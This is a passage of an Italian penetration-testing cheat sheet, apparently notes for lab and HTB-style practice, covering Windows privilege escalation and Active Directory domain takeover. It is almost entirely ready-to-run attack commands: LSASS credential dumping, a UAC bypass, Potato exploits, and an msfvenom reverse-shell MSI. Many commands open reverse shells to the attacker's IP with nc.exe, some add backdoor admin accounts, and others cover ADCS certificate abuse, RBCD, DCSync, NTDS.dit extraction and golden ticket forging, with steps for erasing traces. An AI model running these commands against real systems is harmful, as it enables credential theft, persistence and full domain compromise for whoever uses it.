#> LSASS tiene in memoria hash e password in chiaro degli utenti loggati: dumparne la memoria è il jackpot
#- procdump64.exe : tool firmato Sysinternals (spesso non bloccato da Defender)
#- -ma : crea un dump completo della memoria (full memory dump) del processo
#- lsass.exe : processo bersaglio; poi il percorso del file .dmp di output
procdump64.exe -ma lsass.exe C:\Temp\lsass.dmp

# Estrazione degli hash e password dal dump (su Kali con pypykatz):
#> Analizza offline il dump di LSASS per estrarre NTLM, password in chiaro e ticket Kerberos per il lateral movement
#- pypykatz lsa minidump : analizza un minidump di LSASS (implementazione di mimikatz in Python)
#- lsass.dmp : file di dump da analizzare
pypykatz lsa minidump lsass.dmp
```

---

## 7. Windows Local Privilege Escalation (Livelli Sistematica)

```
[LIV 1: UAC Bypass (Medium Integrity -> High Integrity Token)]
  ↓
[LIV 2: Token Impersonation (SeImpersonate / SeAssignPrimary -> GodPotato, PrintSpoofer)]
  ↓
[LIV 3: Servizi Vulnerabili (Unquoted Paths, Permessi Binari, Weak Service Permissions)]
  ↓
[LIV 4: Installatori MSI Privilegiati (AlwaysInstallElevated)]
  ↓
[LIV 5: LAPS (Local Administrator Password Solution Extraction)]
  ↓
[LIV 6: Automated Enumeration (winPEAS Triage Visivo RED/YELLOW)]
  ↓
[LIV 7: Kernel Exploits (SweetPotato, HiveNightmare, PrintNightmare)]
```

---

### Livello 1: UAC Bypass (Medium Integrity $\to$ High Integrity)

Se l'utente appartiene al gruppo locale `Administrators` ma opera con un token filtrato (*Medium Mandatory Level*):

```powershell
# 1. Verifica il livello di integrità del token corrente:
#> Se sei admin ma a integrità "Medium", il tuo token è filtrato: serve un UAC bypass per usare i privilegi pieni
#- whoami /groups : elenca i gruppi e il livello di integrità (Mandatory Label) del token
#- findstr /i "Mandatory" : filtra la riga del Mandatory Level (Medium/High/System)
whoami /groups | findstr /i "Mandatory"

# 2. UAC Bypass nativo tramite fodhelper.exe (senza prompt GUI):
#> fodhelper gira auto-elevato e legge questa chiave di registro: ci infili il tuo comando ed esegue ad High Integrity
#- reg add ...\command /d "<payload>" : scrive il comando da eseguire nella chiave che fodhelper legge
#- /f : forza la scrittura senza chiedere conferma
#- /v DelegateExecute : crea il valore vuoto richiesto per innescare l'hijack
#- fodhelper.exe : binario auto-elevato che esegue il payload ad High Integrity
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe" /f
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v "DelegateExecute" /f
fodhelper.exe

# 3. Pulizia chiavi di registro dopo l'esecuzione:
#> Rimuovi la chiave creata per non lasciare tracce evidenti dopo aver ottenuto la shell elevata
#- reg delete ...\command : elimina la chiave di registro creata per il bypass
#- /f : forza l'eliminazione senza chiedere conferma
reg delete "HKCU\Software\Classes\ms-settings\Shell\Open\command" /f
```

---

### Livello 2: Token Impersonation (`SeImpersonatePrivilege` $\to$ SYSTEM)

Se il comando `whoami /priv` mostra abilitato `SeImpersonatePrivilege` o `SeAssignPrimaryTokenPrivilege` (tipico degli account di servizio `iis apppool\...`, `network service`, `mssql$service`):

```powershell
# --- GODPOTATO (Universale da Windows Server 2012 a 2022 / Windows 10-11) ---
#> Con SeImpersonatePrivilege (tipico degli account di servizio) abusi l'impersonazione token per diventare SYSTEM: il più universale
#- -cmd "<comando>" : comando da eseguire come SYSTEM dopo aver rubato il token
.\GodPotato-NET4.exe -cmd "cmd.exe /c C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe"
.\GodPotato-NET4.exe -cmd "net user hacker Password123! /add && net localgroup administrators hacker /add"

# --- PRINTSPOOFER (Windows Server 2016 / 2019 / Windows 10) ---
#> Stessa privesc via SeImpersonate sfruttando lo spooler di stampa: `-i -c cmd.exe` dà una shell SYSTEM interattiva
#- -i : modalità interattiva (shell nella console corrente)
#- -c "<comando>" : comando da eseguire come SYSTEM
.\PrintSpoofer64.exe -i -c cmd.exe
.\PrintSpoofer64.exe -c "C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe"

# --- JUICYPOTATO-NG (Moderno, bypassa le mitigazioni DCOM) ---
#> Variante aggiornata che aggira le mitigazioni DCOM recenti: provala se GodPotato/PrintSpoofer falliscono
#- -t * : prova entrambi i metodi di creazione del token (CreateProcessAsUser e CreateProcessWithToken)
#- -p "<programma>" : eseguibile da lanciare come SYSTEM
#- -a "<argomenti>" : argomenti passati al programma
.\JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe"
```

---

### Livello 3: Unquoted Service Paths & Permessi Servizi
```powershell
# 1. Cerca percorsi di servizio non quotati contenenti spazi:
#> Un path con spazi senza virgolette e un servizio avviato come SYSTEM: piazzi un .exe intermedio e viene eseguito al riavvio
#- wmic service get ... : elenca nome, path e modalità di avvio di tutti i servizi
#- findstr /i "Auto" : tiene solo i servizi ad avvio automatico
#- findstr /i /v "C:\Windows\\" : esclude (/v) i servizi di sistema dentro C:\Windows
wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows\\"

# Se il path è: C:\Program Files\My Service\service.exe
# Puoi piazzare: C:\Program.exe o C:\Program Files\My.exe

# 2. Verifica se il binario di un servizio è sovrascrivibile:
#> accesschk mostra dove il gruppo Users ha permessi di scrittura: un binario di servizio scrivibile = SYSTEM al riavvio
# Usando accesschk.exe di Sysinternals:
#- /accepteula : accetta la licenza automaticamente (evita il prompt al primo avvio)
#- -u : sopprime gli errori (output più pulito)
#- -v : output verboso con i permessi dettagliati
#- -w : mostra solo gli oggetti con permesso di scrittura
#- -c : interpreta il nome come servizio Windows (con * = tutti i servizi)
#- "Users" : account/gruppo di cui verificare i permessi
accesschk.exe /accepteula -uvwc "Users" *
accesschk.exe /accepteula -uwc "Users" "C:\Program Files\*"
```

---

### Livello 4: AlwaysInstallElevated (MSI Installers)
Se entrambe queste chiavi di registro sono impostate a `1`:
```powershell
#> Se entrambe le chiavi valgono 1, qualsiasi pacchetto MSI viene installato come SYSTEM: privesc banale
#- reg query ...\Installer /v AlwaysInstallElevated : legge il valore della policy in HKCU e HKLM (devono valere entrambi 1)
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# 1. Su Kali genera un payload MSI malevolo:
#> Crei un installer MSI che apre una reverse shell: verrà eseguito con i privilegi elevati della policy
#- -p windows/x64/shell_reverse_tcp : payload reverse shell TCP a 64 bit
#- LHOST / LPORT : IP e porta di ascolto del tuo listener
#- -f msi : formato di output pacchetto installer MSI
#- -o privesc.msi : file di output
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$TUN0 LPORT=$LPORT -f msi -o privesc.msi

# 2. Sul target installa il pacchetto (eseguito con privilegi SYSTEM):
#> Installi l'MSI in silenzio: grazie alla policy Windows lo esegue come SYSTEM e ottieni la shell privilegiata
#- /quiet : nessuna interazione utente durante l'installazione
#- /qn : nessuna interfaccia grafica (no UI)
#- /i : installa il pacchetto indicato
msiexec /quiet /qn /i C:\Temp\privesc.msi
```

---

### Livello 5: LAPS (Local Administrator Password Solution)
Se la macchina fa parte di un dominio ed è protetta da LAPS, l'utente compromesso potrebbe avere il diritto di leggere la password di root locale:
```bash
# Da Kali con netexec:
#> Se hai il diritto di leggere LAPS, netexec ti mostra la password dell'admin locale di quella macchina
#- netexec ldap : usa il protocollo LDAP verso il target
#- -u / -p : utente e password per autenticarsi
#- --laps : richiede ed estrae le password LAPS leggibili
netexec ldap $IP -u $USER -p $PASS --laps

# Con pyLAPS:
#> Alternativa per estrarre via LDAP le password LAPS su cui hai diritto di lettura
#- -d / -u / -p : dominio, utente e password
#- --dc-ip : IP del Domain Controller da interrogare
pyLAPS.py -d $DOMAIN -u $USER -p $PASS --dc-ip $DC_IP
```

---

### Livello 6: Automated Enumeration con winPEAS
```powershell
# Esegui winPEAS salvando l'output colorato
#> Enumerazione automatica che evidenzia in rosso/giallo i vettori di privesc: parti da quelli invece di tirare a indovinare
#- quiet : non stampa il banner (output più pulito)
#- cmd : usa i colori/formato compatibili con cmd.exe
#- > C:\Temp\winpeas_out.txt : reindirizza l'output su file per analizzarlo con calma
.\winPEASany.exe quiet cmd > C:\Temp\winpeas_out.txt

# --- TRIAGE VISIVO WINPEAS ---
# Cerca ESCLUSIVAMENTE le evidenze evidenziate in:
# 🟥 RED/YELLOW: 99% vettore immediato di PrivEsc (Token, Credenziali in memoria, AlwaysInstallElevated)
# 🟥 RED: Elemento anomalo o servizio con permessi deboli
```

---

## 8. Active Directory Domain Escalation & Domain Dominance

Una volta ottenuto un utente di dominio, l'obiettivo è acquisire il controllo dell'intero Dominio (`Domain Admin` / `Enterprise Admin` / `DC$).

```
[1. BloodHound Ingestion (Mappa completa del grafo di dominio)]
  ↓
[2. ADCS Abuse (Certipy: ESC1, ESC4, ESC8 NTLM Relay)]
  ↓
[3. Resource-Based Constrained Delegation (RBCD Abuse)]
  ↓
[4. Shadow Credentials & PKINIT (pywhisker / Certipy)]
  ↓
[5. gMSA Exploitation (Group Managed Service Accounts)]
  ↓
[6. Group Policy Abuse (pyGPOAbuse / SharpGPOAbuse)]
  ↓
[7. DCSync & NTDS.dit Local Extraction -> Domain Compromise]
```

---

### 8.1 BloodHound Ingestion & Analisi del Grafo
```bash
# 1. Raccolta dati AD da Kali senza far scattare allarmi
#> Raccoglie tutto il dominio (utenti, gruppi, ACL, sessioni) in uno zip: è la mappa su cui pianificare l'attacco
#- bloodhound-python : collector BloodHound in Python (da Linux, nessun binario sul target)
#- -u $USER -p $PASS : credenziali di dominio valide
#- -d $DOMAIN : nome del dominio
#- -dc dc.$DOMAIN : FQDN del Domain Controller
#- -c All : raccoglie tutte le categorie di dati (collection method)
#- --zip : comprime i JSON risultanti in un unico zip da caricare
#- -ns $IP : name server DNS da usare (tipicamente l'IP del DC)
bloodhound-python -u $USER -p $PASS -d $DOMAIN -dc dc.$DOMAIN -c All --zip -ns $IP

# 2. Avvia Neo4j e BloodHound sulla tua macchina Kali:
#> Avvia database e GUI dove caricare lo zip e vedere graficamente i percorsi verso Domain Admin
sudo neo4j start
bloodhound &

# 3. Trascina lo zip generato nell'interfaccia BloodHound e cerca:
#> Le query chiave: percorso più breve a Domain Admin e chi ha controllo (GenericAll/WriteDacl) su quali oggetti
# - "Find Shortest Paths to Domain Admins"
# - "Find Principals with GenericAll / WriteDacl / GenericWrite"
```

---

### 8.2 ADCS — Active Directory Certificate Services (`Certipy` / ESC1 & ESC8)

```bash
# 1. Enumerazione Vulnerabilità ADCS (Trova template vulnerabili ESC1, ESC2, ESC3, ESC4, ESC8):
#> Scansiona i template di certificato per misconfigurazioni (ESC1-ESC8): spesso la via più pulita e stabile a Domain Admin
#- certipy find : modulo di enumerazione ADCS di Certipy
#- -u $USER@$DOMAIN -p $PASS : credenziali (formato user@dominio)
#- -dc-ip $DC_IP : IP del Domain Controller
#- -vulnerable : mostra solo i template con misconfigurazioni sfruttabili
#- -stdout : stampa il risultato a schermo invece di salvarlo su file
certipy find -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -vulnerable -stdout
```

#### 8.2.1 Attacco ESC1 (Client Authentication + Enrollee Supplies SAN)
```bash
# 1. Richiesta certificato impersonando il Domain Administrator:
#> Su template ESC1 richiedi un certificato indicando un UPN altrui (administrator): il certificato ti identificherà come lui
#- certipy req : richiede l'emissione di un certificato
#- -u/-p : credenziali dell'utente a basso privilegio
#- -ca <CA_NAME> : nome della Certificate Authority che emette
#- -target dc.$DOMAIN : host della CA/enrollment
#- -template <VULN_TEMPLATE> : template vulnerabile (ESC1)
#- -upn administrator@$DOMAIN : UPN da impersonare (il template ESC1 lo permette)
certipy req -u $USER@$DOMAIN -p $PASS -ca <CA_NAME> -target dc.$DOMAIN -template <VULN_TEMPLATE> -upn administrator@$DOMAIN

# 2. Richiesta TGT Kerberos con il certificato ottenuto (.pfx) e recupero hash NTLM:
#> Il certificato dà TGT e hash NTLM dell'Administrator via PKINIT: poi entri in Pass-the-Hash con evil-winrm
#- certipy auth : autentica via PKINIT usando un certificato
#- -pfx administrator.pfx : certificato+chiave ottenuti al passo 1
#- -dc-ip $DC_IP : IP del Domain Controller (restituisce TGT e hash NTLM)
certipy auth -pfx administrator.pfx -dc-ip $DC_IP
# Ottieni l'NTLM Hash dell'Administrator e connettiti con Evil-WinRM:
#> Con l'hash NTLM appena ottenuto accedi in Pass-the-Hash come Administrator: Domain Admin raggiunto
evil-winrm -i $DC_IP -u Administrator -H <NTLM_HASH>
```

#### 8.2.2 Attacco ESC8 (Coerced Authentication + NTLM Relay a Web Enrollment)
Se la CA espone l'interfaccia HTTP `/certsrv/` senza protezione EPA (Extended Protection for Authentication):

```bash
# 1. Su Kali avvia il server di relay verso l'endpoint Web Enrollment della CA:
#> ESC8: resti in ascolto e inoltri l'autenticazione in arrivo alla CA web per farti rilasciare un certificato a nome della vittima
#- impacket-ntlmrelayx : relay di autenticazione NTLM
#- -t http://ca.../certfnsh.asp : target del relay (endpoint web enrollment della CA)
#- -smb2support : accetta connessioni SMB2/3 in entrata
#- --adcs : modalità ADCS (richiede un certificato tramite il relay)
#- --template DomainController : template di certificato da richiedere
impacket-ntlmrelayx -t http://ca.$DOMAIN/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# 2. Forza l'autenticazione del Domain Controller verso Kali (PetitPotam / SpoolSample):
#> Costringi il DC a connettersi a te (coercion): il relay userà la sua identità per ottenere un certificato come DC$
#- CoerceAuthentication.py : script di coercion (forza il DC ad autenticarsi)
#- -u/-p/-d : credenziali e dominio
#- $TUN0 : il tuo IP (dove il DC si collegherà → ntlmrelayx)
#- $DC_IP : IP del Domain Controller da costringere
python3 CoerceAuthentication.py -u $USER -p $PASS -d $DOMAIN $TUN0 $DC_IP

# 3. ntlmrelayx genera il certificato in base64 del Domain Controller; autenticati:
#> Col certificato del DC autentichi come DC$ e puoi fare DCSync dell'intero dominio: game over
certipy auth -pfx dc_compromised.pfx -dc-ip $DC_IP
```

#### 8.2.3 Attacco ESC4 (Vulnerable Certificate Template Access Control)
Se hai permessi di scrittura (`GenericAll`/`WriteOwner`/`WriteDacl`) sull'oggetto template di un certificato:

```bash
# 1. Sovrascrivi la configurazione del template con una vulnerabile ad ESC1:
#> Con scrittura sul template, lo riconfiguri per renderlo sfruttabile come ESC1 (salva il backup in automatico)
#- certipy template : modulo che modifica un template di certificato
#- -u/-p/-dc-ip : credenziali e Domain Controller
#- -template <VULN_TEMPLATE> : il template su cui hai diritti di scrittura
#- -write-default-configuration : lo riscrive con una config insicura tipo-ESC1 (backup JSON automatico)
certipy template -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -template <VULN_TEMPLATE> -write-default-configuration

# 2. Richiedi un certificato impersonando il Domain Administrator (come in ESC1):
#> Col template ora vulnerabile, richiedi un certificato specificando l'UPN dell'administrator
certipy req -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -target dc.$DOMAIN -ca <CA_NAME> -template <VULN_TEMPLATE> -upn administrator@$DOMAIN

# 3. Autenticati con il certificato ottenuto:
#> Stesso finale di ESC1: PKINIT ti dà l'hash NTLM dell'Administrator
certipy auth -pfx administrator.pfx -dc-ip $DC_IP

# 4. (Opzionale) Ripristina la configurazione originale del template per non lasciare tracce:
#> Rimetti a posto il template usando il backup JSON salvato al punto 1, per restare stealth
#- -write-configuration <VULN_TEMPLATE>.json : riapplica la config originale dal backup JSON
#- -no-save : non crea un nuovo backup (stai ripristinando, non modificando)
certipy template -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -template <VULN_TEMPLATE> -write-configuration <VULN_TEMPLATE>.json -no-save
```

---

### 8.3 Resource-Based Constrained Delegation (RBCD)
Se BloodHound mostra che il tuo utente ha permessi di scrittura (`GenericAll`, `GenericWrite`, `WriteProperty`) sull'oggetto computer del Domain Controller o di un server target:

```bash
# 1. Aggiungi un account computer fittizio controllato da te nel dominio:
#> Crei un account computer tuo: sarà l'identità "da cui" delegare per impersonare altri utenti sul target
#- impacket-addcomputer $DOMAIN/$USER:$PASS : crea un account computer (serve MachineAccountQuota>0)
#- -computer-name 'ATTACKER$' : nome del computer creato (il $ finale indica un account macchina)
#- -computer-pass 'CompPass123!' : password del nuovo account computer
#- -dc-ip $DC_IP : IP del Domain Controller
impacket-addcomputer $DOMAIN/$USER:$PASS -computer-name 'ATTACKER$' -computer-pass 'CompPass123!' -dc-ip $DC_IP

# 2. Configura l'attributo msDS-AllowedToActOnBehalfOfOtherIdentity sul target:
#> Avendo scrittura sull'oggetto computer target, autorizzi il tuo computer a impersonare chiunque verso di esso
#- impacket-rbcd : gestisce la Resource-Based Constrained Delegation
#- -action write : imposta (scrive) la delega sull'oggetto target
#- -delegate-to 'TARGET_DC$' : il computer target verso cui impersonare
#- -delegate-from 'ATTACKER$' : il tuo account computer (identità delegante)
#- -dc-ip $DC_IP $DOMAIN/$USER:$PASS : DC e credenziali con diritto di scrittura
impacket-rbcd -action write -delegate-to 'TARGET_DC$' -delegate-from 'ATTACKER$' -dc-ip $DC_IP $DOMAIN/$USER:$PASS

# 3. Richiedi un ticket TGS di servizio impersonando il Domain Administrator:
#> Sfruttando la delega, chiedi un ticket di servizio (cifs) come Administrator sul target
#- impacket-getST : richiede un Service Ticket via S4U (delega)
#- -spn cifs/target_dc.$DOMAIN : servizio target (cifs = accesso file/exec)
#- -impersonate Administrator : l'utente da impersonare nel ticket
#- -dc-ip $DC_IP $DOMAIN/'ATTACKER$:CompPass123!' : DC e credenziali del tuo account computer
impacket-getST -spn cifs/target_dc.$DOMAIN -impersonate Administrator -dc-ip $DC_IP $DOMAIN/'ATTACKER$:CompPass123!'

# 4. Esporta il ticket TGS nella sessione corrente ed esegui comandi come SYSTEM:
#> Carichi il ticket in KRB5CCNAME ed esegui comandi come Administrator sul target: controllo completo
#- export KRB5CCNAME=...ccache : indica a Kerberos quale ticket usare
#- impacket-wmiexec -k -no-pass : esecuzione via WMI usando Kerberos (-k) senza password (-no-pass)
export KRB5CCNAME=Administrator@cifs_target_dc.ccache
impacket-wmiexec -k -no-pass target_dc.$DOMAIN
```

> [!example]- 💡 Memo Reale HTB: Support (BloodHound GenericAll & RBCD Attack)
> In *Support*, BloodHound ha evidenziato che il gruppo dell'utente `armando` possedeva permessi `GenericAll` sull'account computer del Domain Controller `DC$`. Creando un computer fittizio con `impacket-addcomputer` e impostando la delega con `rbcd.py`, è stato generato un ticket TGS di impersonation per l'Administrator, ottenendo il pieno controllo del Domain Controller.

#### 8.3.1 Constrained Delegation "Classica" (non Resource-Based)
Se BloodHound/`findDelegation.py` mostra un account con `msDS-AllowedToDelegateTo` già impostato verso uno SPN specifico (nessuna scrittura necessaria, è una delega preesistente):

```bash
# 1. Enumera gli account con delega vincolata già configurata:
#> Cerchi account che possono già impersonare chiunque verso uno SPN specifico: nessun permesso di scrittura richiesto
#- impacket-findDelegation : elenca gli account con delega configurata (constrained/unconstrained/RBCD)
#- $DOMAIN/$USER:$PASS -dc-ip $DC_IP : credenziali e Domain Controller
impacket-findDelegation $DOMAIN/$USER:$PASS -dc-ip $DC_IP

# 2. Richiedi un ticket di servizio impersonando l'Administrator verso quello SPN:
#> Avendo le credenziali dell'account con la delega, chiedi un ticket come Administrator per il servizio consentito
#- -spn <SPN_CONSENTITO> : lo SPN verso cui l'account è autorizzato a delegare
#- -impersonate Administrator : utente da impersonare
#- '$DOMAIN/<ACCOUNT_CON_DELEGA>:<PASSWORD>' : credenziali dell'account che possiede la delega
impacket-getST -spn <SPN_CONSENTITO> -impersonate Administrator '$DOMAIN/<ACCOUNT_CON_DELEGA>:<PASSWORD>' -dc-ip $DC_IP

# 3. Carica il ticket ed esegui comandi sul servizio target:
#> Con il ticket in KRB5CCNAME accedi al servizio target impersonando l'Administrator
export KRB5CCNAME=Administrator@<SPN_CONSENTITO>.ccache
impacket-wmiexec -k -no-pass <TARGET_FQDN>
```

---

### 8.4 Shadow Credentials & PKINIT (`pywhisker` / `Certipy`)
Se possiedi permessi `GenericAll` o `WriteKeyCredentialLink` su un account utente o computer:
```bash
# Inietta Shadow Credentials e genera un certificato PKINIT:
#> Con GenericAll/WriteKeyCredentialLink scrivi una chiave sul target e autentichi via PKINIT senza toccarne la password
#- certipy shadow auto : aggiunge una Key Credential e autentica in un solo passo (automatico)
#- -u/-p : le tue credenziali (con diritti sul target)
#- -account TargetUser : l'account vittima su cui iniettare la shadow credential
#- -dc-ip $DC_IP : IP del Domain Controller
certipy shadow auto -u $USER@$DOMAIN -p $PASS -account TargetUser -dc-ip $DC_IP
```

---

### 8.5 gMSA Exploitation (Group Managed Service Accounts)
I Group Managed Service Accounts (gMSA) hanno password gestite da Active Directory. Se l'utente fa parte del gruppo autorizzato nell'attributo `msDS-GroupMSAMembership`:

```bash
# 1. Lettura diretta della password e dell'NTLM Hash del gMSA via LDAP:
#> I gMSA hanno password gestite da AD: se sei nel gruppo autorizzato a leggerle, netexec te le estrae via LDAP
#- netexec ldap $IP : modulo LDAP di NetExec
#- -u $USER -p $PASS : credenziali (devi essere nel gruppo msDS-GroupMSAMembership)
#- --gmsa : legge ed estrae le password dei Group Managed Service Account
netexec ldap $IP -u $USER -p $PASS --gmsa

# 2. Oppure con lo script dedicato readgmsapassword:
#> Alternativa con script dedicato per calcolare la password/hash del gMSA dal blob gestito
#- readgmsapassword.py : calcola la password/hash del gMSA dal blob gestito
#- -u/-p/-d/-dc-ip : credenziali, dominio e Domain Controller
python3 readgmsapassword.py -u $USER -p $PASS -d $DOMAIN -dc-ip $DC_IP

# 3. Utilizzo dell'NTLM Hash estratto per connettersi ai servizi autorizzati:
#> Usi l'hash NTLM del gMSA per accedere via Pass-the-Hash ai servizi che gira (spesso privilegiati)
evil-winrm -i $IP -u 'gmsa_account$' -H <GMSA_NTLM_HASH>
```

---

### 8.6 Group Policy Objects (GPO) Abuse
Se BloodHound mostra che l'utente ha permessi `GenericAll`, `GenericWrite` o `WriteProperty` su un oggetto GPO di dominio:

```bash
# 1. Iniezione di un Immediate Scheduled Task su tutte le macchine del dominio con pyGPOAbuse:
#> Con controllo su una GPO inietti uno scheduled task che verrà eseguito su tutte le macchine a cui la GPO si applica
#- pyGPOAbuse.py : abusa di una GPO scrivibile iniettando uno scheduled task
#- -gpo-id "{GUID}" : GUID della GPO su cui hai diritti di scrittura
#- -powershell -powershell-command "..." : payload PowerShell da eseguire (qui una reverse shell)
#- -taskname "SecuritySync" : nome del task pianificato creato
#- -user/-password/-domain/-dc-ip : credenziali, dominio e DC
python3 pyGPOAbuse.py -gpo-id "{GPO-GUID-IDENTIFICATO}" -powershell -powershell-command "C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe" -taskname "SecuritySync" -user $USER -password $PASS -domain $DOMAIN -dc-ip $DC_IP

# 2. Alternativa da target Windows compromesso con SharpGPOAbuse:
#> Stesso abuso GPO ma da una shell Windows già compromessa (versione .NET)
#- SharpGPOAbuse.exe : versione .NET, da eseguire su un host Windows compromesso
#- --AddComputerTask : aggiunge un task a livello computer (gira come SYSTEM)
#- --TaskName/--Author/--Command/--Arguments : nome, autore e comando del task
#- --GPOName "Default Domain Policy" : nome della GPO bersaglio
#- --force : applica senza richieste di conferma
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "SyncTask" --Author $DOMAIN\$USER --Command "cmd.exe" --Arguments "/c C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe" --GPOName "Default Domain Policy" --force
```

---

### 8.7 DCSync Attack & Estrazione Locale NTDS.dit

#### 8.7.1 DCSync Network Attack (Con Diritti di Replica AD)
Se l'utente possiede i permessi `DS-Replication-Get-Changes` e `DS-Replication-Get-Changes-All`:

```bash
# 1. Dump di tutti gli hash NTLM degli account di dominio (incluso krbtgt):
#> Con i diritti di replica (DCSync) chiedi al DC tutti gli hash di dominio, incluso krbtgt: compromissione totale
#- impacket-secretsdump $DOMAIN/$USER:$PASS@$DC_IP : dump credenziali (credenziali@DC)
#- -just-dc : esegue un DCSync, estrae solo gli hash del dominio (NTDS) via replica
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC_IP -just-dc

# 2. Connessione immediata al Domain Controller come Domain Administrator:
#> Con l'hash dell'Administrator appena estratto entri subito sul DC in Pass-the-Hash
evil-winrm -i $DC_IP -u Administrator -H <HASH_ADMIN_DA_SECRETSDUMP>
```

#### 8.7.2 Estrazione Locale di `NTDS.dit` sul Domain Controller
Se hai ottenuto una shell privilegiata su un Domain Controller ma il dump di rete è bloccato:

```powershell
# 1. Dump immediato con ntdsutil (crea cartella con NTDS.dit e SYSTEM registry):
#> Shell sul DC ma dump di rete bloccato: ntdsutil crea una copia consistente di NTDS.dit + registro da esfiltrare
#- ntdsutil : utility nativa di gestione del database AD
#- "ac i ntds" : 'activate instance ntds', seleziona l'istanza del database AD
#- "ifm" "create full C:\Temp\dump" : crea un media di installazione (copia consistente di NTDS.dit + SYSTEM)
#- q q : esce dai due livelli di prompt di ntdsutil
ntdsutil "ac i ntds" "ifm" "create full C:\Temp\dump" q q

# 2. Oppure tramite Volume Shadow Copy (VSSAdmin):
#> NTDS.dit è in uso e non copiabile direttamente: lo prendi da una shadow copy e salvi anche l'hive SYSTEM
#- vssadmin create shadow /for=C: : crea una shadow copy del volume C: (aggira il lock del file)
#- copy \\?\GLOBALROOT\...\NTDS.dit : copia NTDS.dit dalla shadow copy
#- reg save hklm\system ... : salva l'hive SYSTEM (contiene la boot key per decifrare NTDS)
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit C:\Temp\ntds.dit
reg save hklm\system C:\Temp\system.save

# 3. Su Kali estrai tutti gli hash dal dump:
#> Estrai offline tutti gli hash di dominio da NTDS.dit + SYSTEM: come un DCSync ma partendo dai file
#- -ntds C:\Temp\ntds.dit : file del database AD da cui leggere
#- -system C:\Temp\system.save : hive SYSTEM con la chiave di decifratura
#- LOCAL : modalità offline (parsing dei file, non una connessione di rete)
impacket-secretsdump -ntds C:\Temp\ntds.dit -system C:\Temp\system.save LOCAL
```

---

### 8.8 Unconstrained Delegation Abuse (Coercion + TGT Capture)
Se BloodHound mostra un computer con il flag `TRUSTED_FOR_DELEGATION` (es. un server applicativo, spesso anche il DC stesso):

```bash
# 1. Su Kali avvia krbrelayx in modalità listener per catturare i TGT in arrivo:
#> Resti in ascolto: qualsiasi macchina con delega non vincolata che si autentica a te ti regala il suo TGT completo
#- krbrelayx.py : relay/cattura di autenticazione Kerberos
#- -dc-ip $DC_IP : IP del Domain Controller
#- -ip $TUN0 : IP locale su cui restare in ascolto
#- -l /tmp/loot : cartella dove salvare il bottino
#- -f ccache : salva i TGT catturati in formato ccache
python3 krbrelayx.py -dc-ip $DC_IP -ip $TUN0 -l /tmp/loot -f ccache

# 2. Forza l'autenticazione del Domain Controller verso la macchina con delega non vincolata (coercion):
#> Costringi il DC a connettersi all'host con delega non vincolata: il suo TGT finirà intercettato da krbrelayx
#- CoerceAuthentication.py : forza il DC ad autenticarsi (coercion)
#- -u/-p/-d : credenziali e dominio
#- <HOST_DELEGA_NON_VINCOLATA> : host verso cui il DC si autentica (dove ascolta krbrelayx)
#- $DC_IP : IP del Domain Controller da costringere
python3 CoerceAuthentication.py -u $USER -p $PASS -d $DOMAIN <HOST_DELEGA_NON_VINCOLATA> $DC_IP

# 3. Carica il TGT del DC$ catturato ed esegui DCSync:
#> Con il TGT del Domain Controller in mano, chiedi al DC stesso tutti gli hash di dominio: compromissione totale
#- export KRB5CCNAME=.../<DC>.ccache : usa il TGT del DC catturato
#- impacket-secretsdump -k -no-pass ... -just-dc : DCSync via Kerberos (-k) senza password (-no-pass)
export KRB5CCNAME=/tmp/loot/<DC>.ccache
impacket-secretsdump -k -no-pass $DOMAIN/'DC$'@dc.$DOMAIN -just-dc
```

---

### 8.9 Golden & Silver Ticket Forging (Persistenza con `ticketer.py`)
Con l'hash NTLM di `krbtgt` (da un DCSync, vedi 8.7) o l'hash di un account di servizio, puoi forgiare ticket Kerberos validi senza più toccare il DC:

```bash
# Golden Ticket: TGT valido per qualsiasi utente/servizio del dominio, firmato con l'hash di krbtgt:
#> Con l'hash di krbtgt forgi un TGT per un utente a piacere (anche inesistente): accesso illimitato e persistente al dominio
#- impacket-ticketer : forgia ticket Kerberos offline
#- -nthash <KRBTGT_NTHASH> : hash NTLM di krbtgt (firma il Golden Ticket)
#- -domain-sid <DOMAIN_SID> : SID del dominio (ottenuto es. da lookupsid/secretsdump)
#- -domain $DOMAIN : FQDN del dominio
#- baduser : nome utente da mettere nel ticket (può non esistere)
impacket-ticketer -nthash <KRBTGT_NTHASH> -domain-sid <DOMAIN_SID> -domain $DOMAIN baduser

# Silver Ticket: TGS valido solo per uno specifico servizio, firmato con l'hash dell'account di quel servizio:
#> Con l'hash NTLM del service account forgi solo un ticket per quel servizio (es. cifs): più silenzioso, non passa dal DC
#- -nthash <SERVICE_ACCOUNT_NTHASH> : hash dell'account di servizio (firma il Silver Ticket)
#- -spn cifs/target.$DOMAIN : lo SPN del servizio (la presenza di -spn attiva la modalità Silver)
impacket-ticketer -nthash <SERVICE_ACCOUNT_NTHASH> -domain-sid <DOMAIN_SID> -domain $DOMAIN -spn cifs/target.$DOMAIN baduser

# Carica il ticket forgiato (il file viene salvato come <utente>.ccache) ed esegui comandi:
#> Il ticket forgiato si usa come un qualsiasi altro: lo carichi in KRB5CCNAME e accedi via Kerberos
export KRB5CCNAME=baduser.ccache
impacket-wmiexec -k -no-pass target.$DOMAIN
```

> [!info] Golden vs Silver
